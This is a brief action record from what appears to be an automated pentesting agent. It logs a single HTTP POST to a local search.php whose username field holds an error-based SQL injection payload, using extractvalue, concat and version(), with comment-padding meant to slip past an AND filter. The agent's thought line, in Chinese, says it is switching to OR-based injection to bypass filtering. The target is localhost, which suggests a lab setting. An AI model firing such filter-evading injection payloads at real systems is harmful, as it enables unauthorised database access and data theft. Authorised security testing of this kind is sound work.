# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 切换OR系报错注入绕过AND过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if error message contains version info","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username='/**/OR/**/extractvalue(1,concat(0x7e,version()))--/**/","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"切换OR系报错注入绕过AND过滤","identifier":"sqli_or_error_based_extractvalue","next_movements":[{"id":"sqli_or_error_based","op":"doing"}]}
```

